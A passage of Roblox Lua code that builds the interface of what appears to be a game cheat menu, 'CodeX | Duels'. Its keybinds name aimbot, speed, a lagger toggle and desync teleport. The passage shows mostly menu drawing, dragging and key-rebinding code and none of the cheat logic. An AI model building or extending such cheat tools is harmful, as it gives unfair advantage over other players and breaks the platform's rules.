    local function _slotHoverColor()
        -- Keep the hover state tied to the active theme.  This prevents the
        -- initial RED accent from leaking into rows after a theme change.
        return _ACC.accentHover
    end

    local function makeDraggable_cyber(dragTarget, moveTarget)
        moveTarget = moveTarget or dragTarget
        local dragging, dragInput, dragStart, startPos = false
        dragTarget.InputBegan:Connect(function(input)
            if guiLocked then return end
            if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
                dragging=true; dragStart=input.Position; startPos=moveTarget.Position
                input.Changed:Connect(function() if input.UserInputState==Enum.UserInputState.End then dragging=false end end)
            end
        end)
        dragTarget.InputChanged:Connect(function(input)
            if input.UserInputType==Enum.UserInputType.MouseMovement or input.UserInputType==Enum.UserInputType.Touch then dragInput=input end
        end)
        UIS.InputChanged:Connect(function(input)
            if input==dragInput and dragging and not guiLocked then
                local delta=input.Position-dragStart
                moveTarget.Position=UDim2.new(startPos.X.Scale,startPos.X.Offset+delta.X,startPos.Y.Scale,startPos.Y.Offset+delta.Y)
            end
        end)
    end

    ShiftLock=ShiftLock or {}
    if ShiftLock.set then pcall(function() ShiftLock.set(false) end) end
    function ShiftLock.set(on)
        ShiftLock.enabled=on==true
        if ShiftLock.connection then ShiftLock.connection:Disconnect();ShiftLock.connection=nil end
        if not ShiftLock.enabled then
            UIS.MouseBehavior=Enum.MouseBehavior.Default
            local char=LP.Character
            local hum=char and char:FindFirstChildOfClass("Humanoid")
            if hum then hum.AutoRotate=true;hum.CameraOffset=Vector3.zero end
            return
        end
        ShiftLock.connection=RunService.RenderStepped:Connect(function()
            if not ShiftLock.enabled then return end
            local char=LP.Character
            local hum=char and char:FindFirstChildOfClass("Humanoid")
            local root=char and char:FindFirstChild("HumanoidRootPart")
            local camera=workspace.CurrentCamera
            if not hum or not root or not camera then return end
            hum.AutoRotate=false
            hum.CameraOffset=Vector3.new(1.75,0,0)
            if UIS.MouseEnabled then UIS.MouseBehavior=Enum.MouseBehavior.LockCenter end
            local look=camera.CFrame.LookVector
            local flat=Vector3.new(look.X,0,look.Z)
            if flat.Magnitude>.001 then
                root.CFrame=CFrame.lookAt(root.Position,root.Position+flat.Unit)
            end
        end)
    end
    function ShiftLock.toggle()
        ShiftLock.set(not ShiftLock.enabled)
    end

    local Keys={
        circle=Enum.KeyCode.E, aimbotV2=Enum.KeyCode.V, speed=Enum.KeyCode.Q, carryMode=Enum.KeyCode.C,
        laggerToggle=Enum.KeyCode.K, guiHide=Enum.KeyCode.RightControl,
        dropBrainrot=Enum.KeyCode.H, tpDown=Enum.KeyCode.T,
        instaReset=Enum.KeyCode.B, autoLeft=Enum.KeyCode.J, autoRight=Enum.KeyCode.L,
        batDesyncTp=Enum.KeyCode.X, shiftLock=Enum.KeyCode.LeftAlt
    }
    local DEFAULT_CONTROLLER_KEYS={
        circle=Enum.KeyCode.ButtonR2, aimbotV2=Enum.KeyCode.ButtonL2, speed=Enum.KeyCode.ButtonL3, carryMode=Enum.KeyCode.ButtonL1,
        laggerToggle=Enum.KeyCode.ButtonR1, guiHide=Enum.KeyCode.ButtonSelect,
        dropBrainrot=Enum.KeyCode.ButtonX, tpDown=Enum.KeyCode.ButtonB,
        instaReset=Enum.KeyCode.ButtonA, autoLeft=Enum.KeyCode.DPadLeft, autoRight=Enum.KeyCode.DPadRight,
        batDesyncTp=Enum.KeyCode.ButtonY, shiftLock=Enum.KeyCode.DPadUp
    }
    _GACC.ControllerKeys={}
    for action,keyCode in pairs(DEFAULT_CONTROLLER_KEYS) do _GACC.ControllerKeys[action]=keyCode end

    pcall(function()
        if not(isfile and isfile("CodeXCC.json")) then return end
        local ok,d=pcall(function() return HS:JSONDecode(readfile("CodeXCC.json")) end)
        if ok and type(d)=="table" and type(d.keys)=="table" then
            for k,v in pairs(d.keys) do
                if v=="__NONE" then
                    Keys[k]=nil
                else
                    local ok2,kc=pcall(function() return Enum.KeyCode[v] end)
                    if ok2 and kc and kc~=Enum.KeyCode.Unknown then
                        if string.match(v,"^Button") or string.match(v,"^DPad") then _GACC.ControllerKeys[k]=kc else Keys[k]=kc end
                    end
                end
            end
        end
        if ok and type(d)=="table" and type(d.controllerKeys)=="table" then
            for k,v in pairs(d.controllerKeys) do
                if v=="__NONE" then
                    _GACC.ControllerKeys[k]=nil
                else
                    local ok2,kc=pcall(function() return Enum.KeyCode[v] end)
                    if ok2 and kc and kc~=Enum.KeyCode.Unknown then _GACC.ControllerKeys[k]=kc end
                end
            end
        end
    end)
    -- Older configs could retain a stock controller bind beside a newly
    -- chosen action on the same physical button.  Keep the non-default entry
    -- (the user's rebind) and remove the colliding default before InputBegan
    -- sees it; this is what makes rebinds win over the old hard-coded map.
    do
        local actions={"laggerToggle","autoLeft","autoRight","circle","aimbotV2","speed","carryMode","guiHide","dropBrainrot","tpDown","instaReset","batDesyncTp","shiftLock"}
        local ownerByCode={}
        for _,action in ipairs(actions) do
            local keyCode=_GACC.ControllerKeys[action]
            if keyCode then
                local previous=ownerByCode[keyCode.Name]
                if not previous then
                    ownerByCode[keyCode.Name]=action
                else
                    local prevKey=_GACC.ControllerKeys[previous]
                    local previousIsDefault=DEFAULT_CONTROLLER_KEYS[previous]==prevKey
                    local currentIsDefault=DEFAULT_CONTROLLER_KEYS[action]==keyCode
                    if previousIsDefault and not currentIsDefault then
                        _GACC.ControllerKeys[previous]=nil
                        ownerByCode[keyCode.Name]=action
                    elseif not previousIsDefault and currentIsDefault then
                        _GACC.ControllerKeys[action]=nil
                    else
                        _GACC.ControllerKeys[action]=nil
                    end
                end
            end
        end
    end
    _GuiKeys = Keys
    -- CodeXCC-style bind records: every action owns one keyboard slot and
    -- one controller slot, and the dispatcher only ever tests these records.
    -- The existing two settings pages and CodeXCC.json fields stay intact.
    local CodeXKeybinds={}
    for action in pairs(DEFAULT_CONTROLLER_KEYS) do
        CodeXKeybinds[action]={kb=Keys[action],gp=_GACC.ControllerKeys[action]}
    end
    local function isGamepadInput(input)
        return input and input.UserInputType and input.UserInputType.Name:match("^Gamepad")~=nil
    end
    local function isBindableInput(input)
        if not input or input.KeyCode==Enum.KeyCode.Unknown then return false end
        return input.UserInputType==Enum.UserInputType.Keyboard or isGamepadInput(input)
    end
    local function codeXKeybindMatch(entry,keyCode)
        return entry and keyCode and (entry.kb==keyCode or entry.gp==keyCode)
    end

    
    local PlayerGui = LP:WaitForChild("PlayerGui")

    local GuiHub=Instance.new("ScreenGui")
    GuiHub.Name="CodeXCC"; GuiHub.ResetOnSpawn=false
    GuiHub.ZIndexBehavior=Enum.ZIndexBehavior.Sibling; GuiHub.Parent=PlayerGui
    GuiRefs.hub=GuiHub

    local Outer=Instance.new("Frame")
    Outer.Name="Outer"; Outer.Size=UDim2.fromOffset(GUI_WIDTH,GUI_HEIGHT); Outer.Position=UDim2.new(0,-GUI_WIDTH-20,0,80)
    Outer.BackgroundTransparency=1; Outer.BorderSizePixel=0; Outer.ClipsDescendants=false; Outer.Parent=GuiHub
    Outer:GetPropertyChangedSignal("Size"):Connect(function() if Outer.Size~=UDim2.fromOffset(GUI_WIDTH,GUI_HEIGHT) then Outer.Size=UDim2.fromOffset(GUI_WIDTH,GUI_HEIGHT) end end)
    GuiRefs.outer=Outer

    local Inner=Instance.new("CanvasGroup")
    Inner.Name="Inner"; Inner.ClipsDescendants=true; Inner.Size=UDim2.new(1,0,1,0)
    -- The sketch uses two different corner treatments: rounded at the
    -- top-left / bottom-right and boxed at the top-right / bottom-left.
    -- Keep the shell square and build that silhouette in the background
    -- layer below, since UICorner cannot target individual corners.
    Inner.BackgroundColor3=C.bg; Inner.BackgroundTransparency=1; Inner.BorderSizePixel=0
    Inner.GroupColor3=Color3.new(1,1,1); Inner.GroupTransparency=0; Inner.Parent=Outer
    local _innerStroke=guiStroke(Inner,_GACC.accent,1.5); GuiRefs.inner=Inner
    _innerStroke.Color=_GACC.accent
    _innerStroke.Thickness=1
    _innerStroke.Transparency=1
    _innerStroke.Enabled=false
    -- Dim the CanvasGroup itself so every descendant, including both square
    -- background continuations, receives exactly the same color multiplier.
    local idleDimTimer=nil
    local idleDimmed=false
    local IDLE_DIM_DELAY=4.5
    local function cancelIdleDimTimer()
        if idleDimTimer then
            pcall(function() task.cancel(idleDimTimer) end)
            idleDimTimer=nil
        end
    end
    local function brightenMainGui()
        idleDimmed=false
        TweenService:Create(Inner,TweenInfo.new(.16,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),{
            GroupColor3=Color3.new(1,1,1)
        }):Play()
        cancelIdleDimTimer()
        idleDimTimer=task.delay(IDLE_DIM_DELAY,function()
            if Outer and Outer.Parent and Outer.Visible then
                idleDimmed=true
                TweenService:Create(Inner,TweenInfo.new(.3,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),{
                    GroupColor3=Color3.fromRGB(133,133,133)
                }):Play()
            end
        end)
    end
    Outer.MouseEnter:Connect(brightenMainGui)
    Outer.MouseMoved:Connect(brightenMainGui)
    Outer.InputBegan:Connect(function(input)
        if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
            brightenMainGui()
        end
    end)
    Inner.MouseEnter:Connect(brightenMainGui)
    Inner.MouseMoved:Connect(brightenMainGui)
    Inner.InputBegan:Connect(function(input)
        if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
            brightenMainGui()
        end
    end)
    brightenMainGui()
    -- One perimeter only: hard joins at the two top corners and segmented
    -- quarter-arcs at the bottom.  It sits outside the clipped panel so every
    -- joint is visible and remains attached while the GUI opens.
    local _topFill=Instance.new("Frame",Outer)
    _topFill.Size=UDim2.fromOffset(GUI_WIDTH,16); _topFill.Position=UDim2.fromOffset(0,0)
    _topFill.BackgroundColor3=C.bg; _topFill.BackgroundTransparency=1; _topFill.BorderSizePixel=0; _topFill.ZIndex=0
    _topFill.Visible=false
    local _topFillScale=Instance.new("UIScale",_topFill); _topFillScale.Scale=GUI_SCALE*.9
    local _borderLayer=Instance.new("Frame",Outer)
    _borderLayer.Size=UDim2.fromOffset(GUI_WIDTH,GUI_HEIGHT); _borderLayer.Position=UDim2.fromOffset(0,0)
    _borderLayer.BackgroundTransparency=1; _borderLayer.BorderSizePixel=0; _borderLayer.ZIndex=25
    _borderLayer.Visible=false
    local _borderScale=Instance.new("UIScale",_borderLayer); _borderScale.Scale=GUI_SCALE*.9
    local function _makeBorderSegment(x1,y1,x2,y2)
        local dx=x2-x1; local dy=y2-y1
        local seg=Instance.new("Frame",_borderLayer)
        seg.AnchorPoint=Vector2.new(0.5,0.5); seg.Position=UDim2.fromOffset((x1+x2)*0.5,(y1+y2)*0.5)
        if dy==0 then
            seg.Size=UDim2.fromOffset(math.abs(dx)+2,2); seg.Rotation=0
        elseif dx==0 then
            seg.Size=UDim2.fromOffset(2,math.abs(dy)+2); seg.Rotation=0
        else
            seg.Size=UDim2.fromOffset(math.sqrt(dx*dx+dy*dy)+1,2); seg.Rotation=math.deg(math.atan2(dy,dx))
        end
        seg.BackgroundColor3=_GACC.accent; seg.BorderSizePixel=0; seg.ZIndex=100
        table.insert(_themeExtRefs,{callback=function(thm) pcall(function() seg.BackgroundColor3=thm.accent end) end})
    end
    local function _makeBorderJoin(x,y)
        local join=Instance.new("Frame",_borderLayer)
        join.AnchorPoint=Vector2.new(0.5,0.5); join.Position=UDim2.fromOffset(x,y)
        join.Size=UDim2.fromOffset(3,3); join.BackgroundColor3=_GACC.accent; join.BorderSizePixel=0; join.ZIndex=101
        table.insert(_themeExtRefs,{callback=function(thm) pcall(function() join.BackgroundColor3=thm.accent end) end})
    end
    _makeBorderSegment(0,0,GUI_WIDTH-1,0)
    _makeBorderSegment(GUI_WIDTH-1,0,GUI_WIDTH-1,GUI_HEIGHT-15)
    _makeBorderSegment(GUI_WIDTH-15,GUI_HEIGHT-1,14,GUI_HEIGHT-1)
    _makeBorderSegment(0,GUI_HEIGHT-15,0,0)
    for i=0,15 do
        local a1=(math.pi*0.5)*(i/16); local a2=(math.pi*0.5)*((i+1)/16)
        _makeBorderSegment(GUI_WIDTH-15+14*math.cos(a1),GUI_HEIGHT-15+14*math.sin(a1),GUI_WIDTH-15+14*math.cos(a2),GUI_HEIGHT-15+14*math.sin(a2))
        _makeBorderSegment(14-14*math.cos(a1),GUI_HEIGHT-15+14*math.sin(a1),14-14*math.cos(a2),GUI_HEIGHT-15+14*math.sin(a2))
    end
    _makeBorderJoin(0,0); _makeBorderJoin(GUI_WIDTH-1,0)
    local openScale=Instance.new("UIScale",Inner); openScale.Scale=GUI_SCALE*guiScaleValue*.9
    local function applyGuiScale()
        local target=GUI_SCALE*guiScaleValue
        openScale.Scale=target;_borderScale.Scale=target;_topFillScale.Scale=target
    end
    _GACC.applyGuiScale=applyGuiScale
    TweenService:Create(openScale,TweenInfo.new(0.42,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=GUI_SCALE*guiScaleValue}):Play()
    TweenService:Create(_borderScale,TweenInfo.new(0.42,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=GUI_SCALE*guiScaleValue}):Play()
    TweenService:Create(_topFillScale,TweenInfo.new(0.42,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=GUI_SCALE*guiScaleValue}):Play()
    task.delay(.45,function()
        if not openScale.Parent then return end
        applyGuiScale()
    end)
    local cornerL=Instance.new("Frame",Inner)
    cornerL.Size=UDim2.new(0,18,0,2); cornerL.Position=UDim2.new(0,8,1,-9)
    cornerL.BackgroundColor3=_GACC.accentDark; cornerL.BackgroundTransparency=0.25; cornerL.BorderSizePixel=0; cornerL.ZIndex=10; cornerL.Visible=false
    local cornerLV=Instance.new("Frame",Inner)
    cornerLV.Size=UDim2.new(0,2,0,8); cornerLV.Position=UDim2.new(0,8,1,-15)
    cornerLV.BackgroundColor3=_GACC.accentDark; cornerLV.BackgroundTransparency=0.25; cornerLV.BorderSizePixel=0; cornerLV.ZIndex=10; cornerLV.Visible=false
    local cornerR=Instance.new("Frame",Inner)
    cornerR.Size=UDim2.new(0,18,0,2); cornerR.Position=UDim2.new(1,-26,1,-9)
    cornerR.BackgroundColor3=_GACC.accentDark; cornerR.BackgroundTransparency=0.25; cornerR.BorderSizePixel=0; cornerR.ZIndex=10; cornerR.Visible=false
    local cornerRV=Instance.new("Frame",Inner)
    cornerRV.Size=UDim2.new(0,2,0,8); cornerRV.Position=UDim2.new(1,-10,1,-15)
    cornerRV.BackgroundColor3=_GACC.accentDark; cornerRV.BackgroundTransparency=0.25; cornerRV.BorderSizePixel=0; cornerRV.ZIndex=10; cornerRV.Visible=false
    table.insert(_themeExtRefs,{callback=function(thm)
        pcall(function()
            cornerL.BackgroundColor3=thm.accentDark; cornerLV.BackgroundColor3=thm.accentDark
            cornerR.BackgroundColor3=thm.accentDark; cornerRV.BackgroundColor3=thm.accentDark
        end)
    end})
    Outer.Position=UDim2.new(0,20,0,80)

    

    local HEADER_H=DEVICE_IS_MOBILE and 74 or 94
    local HEADER_TEXT_SIZE=DEVICE_IS_MOBILE and 22 or 28
    local refreshContentCanvas
    do
    local BgCont=Instance.new("Frame")
    BgCont.Name="BackgroundContainer"; BgCont.Size=UDim2.new(1,0,1,0)
    BgCont.BackgroundTransparency=1; BgCont.ZIndex=0; BgCont.ClipsDescendants=true; BgCont.Parent=Inner; guiCorner(BgCont,60)

    local BgGrad=Instance.new("Frame")
    BgGrad.Name="BgGrad"; BgGrad.Size=UDim2.new(1,0,1,0); BgGrad.BackgroundColor3=Color3.fromRGB(4,4,4)
    BgGrad.BorderSizePixel=0; BgGrad.ZIndex=0; BgGrad.Parent=BgCont; guiCorner(BgGrad,60)
    local grad=Instance.new("UIGradient")
    grad.Color=ColorSequence.new({
        ColorSequenceKeypoint.new(0,   Color3.fromRGB(2,2,2)),
        ColorSequenceKeypoint.new(0.35,Color3.fromRGB(6,6,6)),
        ColorSequenceKeypoint.new(0.65,Color3.fromRGB(6,6,6)),
        ColorSequenceKeypoint.new(1,   Color3.fromRGB(2,2,2)),
    })
    grad.Rotation=135; grad.Parent=BgGrad; GuiRefs.bgGrad=BgGrad
    task.spawn(function()
        local t=0
        while grad and grad.Parent do
            t=t+0.012
            grad.Offset=Vector2.new(math.sin(t)*0.12,math.cos(t*0.7)*0.08)
            grad.Rotation=135+math.sin(t*0.5)*8
            task.wait(0.04)
        end
    end)

    

    local BgImg=Instance.new("ImageLabel")
    BgImg.Name="BackgroundImage"; BgImg.Size=UDim2.new(1,0,1,0); BgImg.BackgroundTransparency=1
    BgImg.Image=""; BgImg.ScaleType=Enum.ScaleType.Crop; BgImg.ZIndex=0; BgImg.Visible=false
    BgImg.Parent=BgCont; local BgImgCorner=guiCorner(BgImg,60); GuiRefs.backgroundImage=BgImg; bgImageRef=BgImg
    -- Restore the genuinely square top-right and bottom-left corners. Each
    -- corner contains a full-size copy of the selected background, offset so
    -- its pixels line up with the main image instead of becoming a black block.
    local function makeSquareImageCorner(name,cornerPosition,imagePosition)
        -- Parent to Inner rather than BgCont. BgCont carries the 50px UICorner,
        -- which otherwise clips these square continuations and lets the rounded
        -- silhouette show underneath.
        local corner=Instance.new("Frame",Inner)
        corner.Name=name;corner.Size=UDim2.fromOffset(62,62);corner.Position=cornerPosition
        corner.BackgroundColor3=C.bg;corner.BorderSizePixel=0
        corner.ClipsDescendants=true;corner.ZIndex=1
        local imageCopy=Instance.new("ImageLabel",corner)
        imageCopy.Name="BackgroundContinuation";imageCopy.Size=UDim2.fromOffset(GUI_WIDTH,GUI_HEIGHT)
        imageCopy.Position=imagePosition;imageCopy.BackgroundTransparency=1
        imageCopy.ScaleType=Enum.ScaleType.Crop;imageCopy.ZIndex=2
        local function syncCornerImage()
            imageCopy.Image=BgImg.Image
            imageCopy.ImageColor3=BgImg.ImageColor3
            imageCopy.ImageTransparency=BgImg.ImageTransparency
            imageCopy.Visible=BgImg.Visible
            corner.BackgroundColor3=BgGrad.BackgroundColor3
        end
        syncCornerImage()
        BgImg:GetPropertyChangedSignal("Image"):Connect(syncCornerImage)
        BgImg:GetPropertyChangedSignal("ImageColor3"):Connect(syncCornerImage)
        BgImg:GetPropertyChangedSignal("ImageTransparency"):Connect(syncCornerImage)
        BgImg:GetPropertyChangedSignal("Visible"):Connect(syncCornerImage)
        return corner
    end
    makeSquareImageCorner(
        "BoxedTopRight",
        UDim2.new(1,-62,0,0),
        UDim2.fromOffset(-(GUI_WIDTH-62),0)
    )
    makeSquareImageCorner(
        "BoxedBottomLeft",
        UDim2.new(0,0,1,-62),
        UDim2.fromOffset(0,-(GUI_HEIGHT-62))
    )
    bgImageContainer=BgCont; bgImageCorner=BgImgCorner
    addBackgroundStarsLayer(BgCont,"CodeXBackgroundStars",3)
    applyBackgroundImage()

    
    local HF=Instance.new("Frame")
    HF.Name="HeaderFrame"; HF.Size=UDim2.new(1,0,0,HEADER_H); HF.BackgroundColor3=Color3.fromRGB(5,6,10); HF.BackgroundTransparency=1
    HF.BorderSizePixel=0; HF.Parent=Inner; HF.ZIndex=2
    makeDraggable_cyber(HF, Outer)

    do
        local headerPlate=Instance.new("Frame",HF)
        headerPlate.Name="PrivateHeaderPlate"; headerPlate.Position=UDim2.new(0,6,0,5); headerPlate.Size=UDim2.new(1,-12,0,HEADER_H-13)
        headerPlate.BackgroundColor3=Color3.fromRGB(12,13,17); headerPlate.BackgroundTransparency=1; headerPlate.BorderSizePixel=0; headerPlate.ZIndex=2
        headerPlate.Visible=false
        guiCorner(headerPlate,10)
        local plateStroke=guiStroke(headerPlate,Color3.fromRGB(72,76,88),1); plateStroke.Transparency=.48
        local plateGrad=Instance.new("UIGradient",headerPlate)
        plateGrad.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,Color3.fromRGB(23,24,30)),ColorSequenceKeypoint.new(.48,Color3.fromRGB(10,11,15)),ColorSequenceKeypoint.new(1,Color3.fromRGB(5,6,9))})
        plateGrad.Rotation=12
        local topLine=Instance.new("Frame",HF)
        topLine.Position=UDim2.new(0,28,0,6); topLine.Size=UDim2.new(0,DEVICE_IS_MOBILE and 116 or 148,0,2); topLine.BackgroundColor3=Color3.fromRGB(177,181,192); topLine.BorderSizePixel=0; topLine.ZIndex=3
        topLine.Visible=false
        guiCorner(topLine,2)
        local lineFade=Instance.new("UIGradient",topLine)
        lineFade.Transparency=NumberSequence.new({NumberSequenceKeypoint.new(0,.15),NumberSequenceKeypoint.new(.72,.48),NumberSequenceKeypoint.new(1,1)})
        table.insert(_themeExtRefs,{callback=function(thm) pcall(function()
            headerPlate.BackgroundColor3=Color3.fromRGB(10,11,17)
            plateStroke.Color=thm.accentDark
            topLine.BackgroundColor3=thm.accent
        end) end})
    end

    local TL=Instance.new("TextLabel")
    TL.AnchorPoint=Vector2.new(0,0); TL.Position=UDim2.new(0,14,0,12); TL.Size=UDim2.new(1,-118,0,32); TL.BackgroundTransparency=1
    TL.Text="CodeX | Duels"; TL.TextColor3=C.text; TL.TextSize=HEADER_TEXT_SIZE; TL.Font=Enum.Font.GothamBlack
    TL.TextXAlignment=Enum.TextXAlignment.Left; TL.Parent=HF; TL.ZIndex=3; TL.Visible=false
    local headerShimmer=Instance.new("UIGradient",TL)
    headerShimmer.Color=_gAccentGrad(0)
    task.spawn(function()
        while TL and TL.Parent do
            local now=tick()
            headerShimmer.Color=_gAccentGrad(now)
            headerShimmer.Offset=Vector2.new(math.sin(now*.65)*.55,0)
            task.wait(.04)
        end
    end)
    local PrivateTL=Instance.new("TextLabel")
    PrivateTL.Position=UDim2.new(0,DEVICE_IS_MOBILE and 94 or 114,0,12); PrivateTL.Size=UDim2.new(0,DEVICE_IS_MOBILE and 42 or 52,0,32); PrivateTL.BackgroundTransparency=1
    -- The old split title produced two visible CodeX labels. Keep the
    -- compatibility reference for the shimmer code, but hide the duplicate.
    PrivateTL.Text=""; PrivateTL.Visible=false; PrivateTL.TextColor3=Color3.fromRGB(215,218,226); PrivateTL.TextSize=HEADER_TEXT_SIZE; PrivateTL.Font=Enum.Font.GothamBlack
    PrivateTL.TextXAlignment=Enum.TextXAlignment.Left; PrivateTL.TextStrokeColor3=Color3.fromRGB(91,95,106); PrivateTL.TextStrokeTransparency=.58; PrivateTL.Parent=HF; PrivateTL.ZIndex=3
    table.insert(_themeExtRefs,{callback=function(thm) pcall(function() TL.TextColor3=thm.accent end) end})
    local privateGrad=Instance.new("UIGradient",PrivateTL)
    privateGrad.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,Color3.fromRGB(92,96,108)),ColorSequenceKeypoint.new(.42,Color3.fromRGB(174,178,189)),ColorSequenceKeypoint.new(.58,Color3.fromRGB(246,247,250)),ColorSequenceKeypoint.new(1,Color3.fromRGB(113,117,129))})
    privateGrad.Offset=Vector2.new(-1,0)
    task.spawn(function()
        while PrivateTL and PrivateTL.Parent do
            privateGrad.Offset=Vector2.new(-1,0)
            TweenService:Create(privateGrad,TweenInfo.new(3,Enum.EasingStyle.Quint,Enum.EasingDirection.InOut),{Offset=Vector2.new(1,0)}):Play()
            task.wait(6)
        end
    end)

    do
        local pipLayouts={
            [1]={{0.5,0.5}},
            [2]={{0.28,0.28},{0.72,0.72}},
            [3]={{0.28,0.28},{0.5,0.5},{0.72,0.72}},
            [4]={{0.28,0.28},{0.72,0.28},{0.28,0.72},{0.72,0.72}},
            [5]={{0.28,0.28},{0.72,0.28},{0.5,0.5},{0.28,0.72},{0.72,0.72}},
            [6]={{0.28,0.24},{0.72,0.24},{0.28,0.5},{0.72,0.5},{0.28,0.76},{0.72,0.76}},
        }
        local function makeCodeXLogo(size,pos,value,baseRotation,phase)
            if false then
            local shadow=Instance.new("Frame",HF)
            shadow.Size=UDim2.new(0,size,0,size)
            shadow.Position=UDim2.new(pos.X.Scale,pos.X.Offset+2,pos.Y.Scale,pos.Y.Offset+3)
            shadow.Rotation=baseRotation; shadow.BackgroundColor3=Color3.fromRGB(0,0,0)
            shadow.BackgroundTransparency=0.58; shadow.BorderSizePixel=0; shadow.ZIndex=3
            guiCorner(shadow,math.max(4,math.floor(size*0.25)))
            local depth=Instance.new("Frame",HF)
            depth.Size=UDim2.new(0,size,0,size); depth.Position=UDim2.new(pos.X.Scale,pos.X.Offset+1,pos.Y.Scale,pos.Y.Offset+2)
            depth.Rotation=baseRotation; depth.BackgroundColor3=Color3.fromRGB(84,87,100)
            depth.BackgroundTransparency=.08; depth.BorderSizePixel=0; depth.ZIndex=4
            guiCorner(depth,math.max(4,math.floor(size*.25)))
            local die=Instance.new("Frame",HF)
            die.Size=UDim2.new(0,size,0,size); die.Position=pos; die.Rotation=baseRotation
            die.BackgroundColor3=Color3.fromRGB(222,224,232); die.BackgroundTransparency=0.03
            die.BorderSizePixel=0; die.ZIndex=5; die.Active=true; guiCorner(die,math.max(4,math.floor(size*0.25)))
            local dieStroke=guiStroke(die,_ACC.accentDark,1)
            local dieGrad=Instance.new("UIGradient",die)
            dieGrad.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,Color3.fromRGB(255,255,255)),ColorSequenceKeypoint.new(0.55,Color3.fromRGB(205,208,218)),ColorSequenceKeypoint.new(1,Color3.fromRGB(135,138,150))})
            dieGrad.Rotation=35
            local innerRim=Instance.new("Frame",die)
            innerRim.Size=UDim2.new(1,-4,1,-4); innerRim.Position=UDim2.new(0,2,0,2)
            innerRim.BackgroundTransparency=1; innerRim.BorderSizePixel=0; innerRim.ZIndex=6
            guiCorner(innerRim,math.max(3,math.floor(size*.2)))
            local innerRimStroke=Instance.new("UIStroke",innerRim)
            innerRimStroke.Color=Color3.fromRGB(255,255,255); innerRimStroke.Transparency=.68; innerRimStroke.Thickness=.7
            local bevel=Instance.new("Frame",die)
            bevel.Size=UDim2.new(1,-6,0,1); bevel.Position=UDim2.new(0,3,0,2)
            bevel.BackgroundColor3=Color3.fromRGB(255,255,255); bevel.BackgroundTransparency=0.2
            bevel.BorderSizePixel=0; bevel.ZIndex=6; guiCorner(bevel,1)
            local lowerBevel=Instance.new("Frame",die)
            lowerBevel.Size=UDim2.new(1,-6,0,2); lowerBevel.Position=UDim2.new(0,3,1,-4)
            lowerBevel.BackgroundColor3=Color3.fromRGB(80,83,96); lowerBevel.BackgroundTransparency=0.45
            lowerBevel.BorderSizePixel=0; lowerBevel.ZIndex=6; guiCorner(lowerBevel,2)
            local shine=Instance.new("Frame",die)
            shine.Size=UDim2.new(0,math.max(3,math.floor(size*0.22)),0,math.max(3,math.floor(size*0.22)))
            shine.Position=UDim2.new(0,2,0,2); shine.BackgroundColor3=Color3.fromRGB(255,255,255)
            shine.BackgroundTransparency=0.5; shine.BorderSizePixel=0; shine.ZIndex=6; guiCorner(shine,size)
            local pipSize=math.max(2,math.floor(size*0.14))
            for _,point in ipairs(pipLayouts[value] or pipLayouts[1]) do
                local pip=Instance.new("Frame",die)
                pip.AnchorPoint=Vector2.new(0.5,0.5); pip.Position=UDim2.new(point[1],0,point[2],0)
                pip.Size=UDim2.new(0,pipSize,0,pipSize); pip.BackgroundColor3=Color3.fromRGB(18,18,25)
                pip.BorderSizePixel=0; pip.ZIndex=7; guiCorner(pip,pipSize)
                local pipGlow=Instance.new("UIStroke",pip)
                pipGlow.Color=Color3.fromRGB(255,255,255); pipGlow.Transparency=0.78; pipGlow.Thickness=0.6
            end
            local dieScale=Instance.new("UIScale",die)
            die.MouseEnter:Connect(function()
                TweenService:Create(dieScale,TweenInfo.new(0.18,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=1.18}):Play()
                TweenService:Create(dieStroke,TweenInfo.new(0.18),{Color=_ACC.accent,Transparency=0}):Play()
                TweenService:Create(shadow,TweenInfo.new(0.18),{BackgroundTransparency=0.42}):Play()
            end)
            die.MouseLeave:Connect(function()
                TweenService:Create(dieScale,TweenInfo.new(0.2,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Scale=1}):Play()
                TweenService:Create(dieStroke,TweenInfo.new(0.2),{Color=_ACC.accentDark,Transparency=0}):Play()
                TweenService:Create(shadow,TweenInfo.new(0.2),{BackgroundTransparency=0.58}):Play()
            end)
            task.spawn(function()
                task.wait((phase%3)*.12)
                while die and die.Parent do
                    local rise=TweenInfo.new(.2,Enum.EasingStyle.Back,Enum.EasingDirection.Out)
                    local land=TweenInfo.new(.34,Enum.EasingStyle.Back,Enum.EasingDirection.Out)
                    for i=1,3 do
                        local spark=Instance.new("Frame",HF)
                        spark.AnchorPoint=Vector2.new(.5,.5)
                        spark.Position=UDim2.new(pos.X.Scale,pos.X.Offset+size*.5,pos.Y.Scale,pos.Y.Offset+size*.5)
                        spark.Size=UDim2.fromOffset(i==1 and 3 or 2,i==1 and 3 or 2)
                        spark.BackgroundColor3=i==1 and Color3.fromRGB(255,255,255) or _ACC.accent
                        spark.BackgroundTransparency=.08; spark.BorderSizePixel=0; spark.Rotation=45; spark.ZIndex=7
                        guiCorner(spark,1)
                        local sx=(i-2)*(size*.7); local sy=(i%2==0 and -1 or 1)*(size*.45)
                        TweenService:Create(spark,TweenInfo.new(.42,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{
                            Position=UDim2.new(pos.X.Scale,pos.X.Offset+size*.5+sx,pos.Y.Scale,pos.Y.Offset+size*.5+sy),
                            BackgroundTransparency=1,Rotation=180,Size=UDim2.fromOffset(1,1)
                        }):Play()
                        task.delay(.45,function() pcall(function() spark:Destroy() end) end)
                    end
                    TweenService:Create(die,rise,{Rotation=baseRotation+190,Position=UDim2.new(pos.X.Scale,pos.X.Offset,pos.Y.Scale,pos.Y.Offset-4)}):Play()
                    TweenService:Create(depth,rise,{Rotation=baseRotation+190,Position=UDim2.new(pos.X.Scale,pos.X.Offset+1,pos.Y.Scale,pos.Y.Offset-1)}):Play()
